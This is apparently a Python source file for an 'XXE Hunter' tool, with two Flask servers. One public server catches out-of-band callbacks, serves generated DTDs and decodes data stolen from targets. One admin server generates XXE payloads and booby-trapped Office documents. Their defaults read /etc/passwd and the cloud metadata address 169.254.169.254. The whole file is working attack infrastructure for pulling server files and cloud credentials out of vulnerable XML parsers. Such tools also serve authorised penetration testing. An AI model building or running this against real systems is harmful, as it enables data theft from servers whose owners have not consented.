"""Two Flask apps:

1. catcher  — public-facing. Catches every HTTP callback, serves the
              generated .dtd files, and decodes exfiltrated data.
2. admin    — localhost-only dashboard + JSON API.

They run on separate ports/threads so any request to the catcher port can
be treated as a target callback, while the dashboard stays private.
"""
import os
import io
import json
import threading
import urllib.request
import urllib.parse
from functools import wraps

from flask import (Flask, request, jsonify, Response,
                   send_from_directory, send_file, abort)
from werkzeug.serving import make_server

from . import payloads, office

STATIC_DIR = os.path.join(os.path.dirname(os.path.dirname(__file__)), "static")


# ─────────────────────────── helpers ───────────────────────────

def callback_host(cfg):
    """Host:port that targets call back to.

    Local testing runs the catcher on a non-standard port (e.g. 8888), so
    the callback URL MUST include it or the target can't reach us. On a VPS
    the catcher usually sits on port 80, where the port is omitted. If the
    user already put a port (or scheme) in callback_domain, leave it alone.
    """
    domain = str(cfg.get("callback_domain", "localhost"))
    if ":" in domain:            # user specified a port already
        return domain
    port = int(cfg.get("catcher_port", 8888))
    return domain if port == 80 else f"{domain}:{port}"


def _client_ip(req):
    fwd = req.headers.get("X-Forwarded-For")
    if fwd:
        return fwd.split(",")[0].strip()
    return req.remote_addr or "?"


def _probe_from_path(path, callback_domain=None):
    # /probe-001.dtd  -> probe-001  ;  /probe-001?... -> probe-001
    seg = path.strip("/").split("/")[0]
    seg = seg.split("?")[0]
    if seg.endswith(".dtd"):
        seg = seg[:-4]
    return seg or None


def _fire_webhook(url, proto, source_ip, probe):
    if not url:
        return
    payload = {"text": f"[XXE Hunter] {proto} callback from {source_ip} "
                       f"(probe={probe})"}
    try:
        req = urllib.request.Request(
            url, data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=4)
    except Exception:
        pass


# ─────────────────────────── catcher ───────────────────────────

def build_catcher(storage, cfg, registry=None):
    app = Flask("xxe_catcher", static_folder=None)
    cb_host = callback_host(cfg)
    webhook = cfg.get("webhook_url", "")

    def notify(proto, ip, probe):
        if webhook:
            threading.Thread(
                target=_fire_webhook,
                args=(webhook, proto, ip, probe), daemon=True).start()

    @app.route("/", defaults={"path": ""},
               methods=["GET", "POST", "PUT", "HEAD"])
    @app.route("/<path:path>",
               methods=["GET", "POST", "PUT", "HEAD"])
    def catch(path):
        ip = _client_ip(request)
        probe = _probe_from_path(path)
        full = request.full_path if request.query_string else "/" + path
        headers = {k: v for k, v in request.headers.items()}

        # Serve a generated DTD when the target asks for /<id>.dtd.
        if path.endswith(".dtd"):
            pid = path[:-4]
            dtd_body = registry.get(pid) if registry else None
            if dtd_body is None:
                # fall back to query-string-driven generation
                ptype = request.args.get("t", "basic-dtd")
                tfile = request.args.get("file", "/etc/passwd")
                wrap = request.args.get("w", "none")
                try:
                    gen = payloads.generate(ptype, cb_host, pid,
                                            target_file=tfile, wrapper=wrap)
                    dtd_body = gen["dtd"] or ""
                except ValueError:
                    dtd_body = ""
            raw = (f"GET {full} HTTP/1.1  (DTD fetch)\n"
                   f"source: {ip}\nUA: {headers.get('User-Agent','')}")
            storage.add(proto="DTD", source_ip=ip, probe_id=pid,
                        query_name="/" + path, method=request.method,
                        raw=raw, meta={"headers": headers})
            notify("DTD", ip, pid)
            return Response(dtd_body, mimetype="application/xml-dtd")

        # Otherwise it's an exfil / ping callback.
        exfil_parts = []
        for k, v in request.args.items():
            if k in ("d", "c", "x", "f", "data") and v:
                exfil_parts.append(urllib.parse.unquote(v))
        body = request.get_data(as_text=True)
        if body:
            exfil_parts.append(body[:4000])
        exfil = " | ".join(exfil_parts) if exfil_parts else None

        raw_lines = [f"{request.method} {full} HTTP/1.1"]
        raw_lines += [f"{k}: {v}" for k, v in headers.items()]
        if body:
            raw_lines += ["", body[:4000]]
        if exfil:
            raw_lines += ["", f"[decoded exfil] {exfil}"]
        raw = "\n".join(raw_lines)

        storage.add(proto="HTTP", source_ip=ip, probe_id=probe,
                    query_name="/" + path, method=request.method,
                    exfil=exfil, raw=raw, meta={"headers": headers})
        notify("HTTP", ip, probe)
        # 1x1 gif keeps image-fetching parsers happy
        return Response(b"GIF89a", mimetype="image/gif")

    return app


# ─────────────────────────── admin ───────────────────────────

def build_admin(storage, cfg, registry=None):
    app = Flask("xxe_admin", static_folder=None)
    token = cfg.get("admin_token", "")

    def require_token(fn):
        @wraps(fn)
        def wrapper(*a, **kw):
            if token and request.args.get("token") != token:
                abort(403)
            return fn(*a, **kw)
        return wrapper

    @app.route("/")
    @require_token
    def index():
        return send_from_directory(STATIC_DIR, "index.html")

    @app.route("/<path:fname>")
    def static_files(fname):
        if fname.startswith("api/"):
            abort(404)
        return send_from_directory(STATIC_DIR, fname)

    @app.route("/api/hits")
    @require_token
    def api_hits():
        return jsonify(storage.list(limit=int(request.args.get("limit", 500))))

    @app.route("/api/hit/<int:hit_id>")
    @require_token
    def api_hit(hit_id):
        h = storage.get(hit_id)
        return (jsonify(h), 200) if h else ("not found", 404)

    @app.route("/api/stats")
    @require_token
    def api_stats():
        return jsonify(storage.stats())

    @app.route("/api/clear", methods=["POST"])
    @require_token
    def api_clear():
        storage.clear()
        return jsonify({"ok": True})

    @app.route("/api/config")
    @require_token
    def api_config():
        return jsonify({
            "callback_domain": cfg.get("callback_domain"),
            "callback_host": callback_host(cfg),
            "public_ip": cfg.get("public_ip"),
            "catcher_port": cfg.get("catcher_port"),
            "dns_enabled": cfg.get("dns_enabled"),
            "payload_types": payloads.PAYLOAD_TYPES,
            "wrappers": payloads.WRAPPERS,
        })

    @app.route("/api/payload", methods=["POST"])
    @require_token
    def api_payload():
        data = request.get_json(force=True, silent=True) or {}
        pid = data.get("probe_id", "probe-001")
        try:
            gen = payloads.generate(
                data.get("type", "basic-dtd"),
                callback_host(cfg),
                pid,
                target_file=data.get("target_file", "/etc/passwd"),
                ssrf_url=data.get(
                    "ssrf_url", "http://169.254.169.254/latest/meta-data/"),
                wrapper=data.get("wrapper", "none"),
            )
            if registry and gen.get("dtd"):
                registry.register(pid, gen["dtd"],
                                  meta={"type": data.get("type")})
            return jsonify(gen)
        except ValueError as e:
            return jsonify({"error": str(e)}), 400

    @app.route("/api/office", methods=["POST"])
    @require_token
    def api_office():
        data = request.get_json(force=True, silent=True) or {}
        pid = data.get("probe_id", "probe-001")
        fmt = data.get("format", "docx")
        try:
            fname, blob, embedded, dtd, note = office.generate_office(
                fmt,
                callback_host(cfg),
                pid,
                target_file=data.get("target_file", "/etc/passwd"),
                wrapper=data.get("wrapper", "php-base64"),
                part=data.get("part"),
            )
        except ValueError as e:
            return jsonify({"error": str(e)}), 400
        if registry:
            registry.register(pid, dtd, meta={"type": fmt})

        if data.get("preview"):
            return jsonify({"filename": fname, "embedded": embedded,
                            "dtd": dtd, "note": note,
                            "size": len(blob)})
        return send_file(
            io.BytesIO(blob), as_attachment=True, download_name=fname,
            mimetype="application/octet-stream")

    return app


# ─────────────────────────── runners ───────────────────────────

class ServerThread(threading.Thread):
    def __init__(self, app, host, port):
        super().__init__(daemon=True)
        self.srv = make_server(host, port, app, threaded=True)
        self.host, self.port = host, port

    def run(self):
        self.srv.serve_forever()

    def shutdown(self):
        self.srv.shutdown()
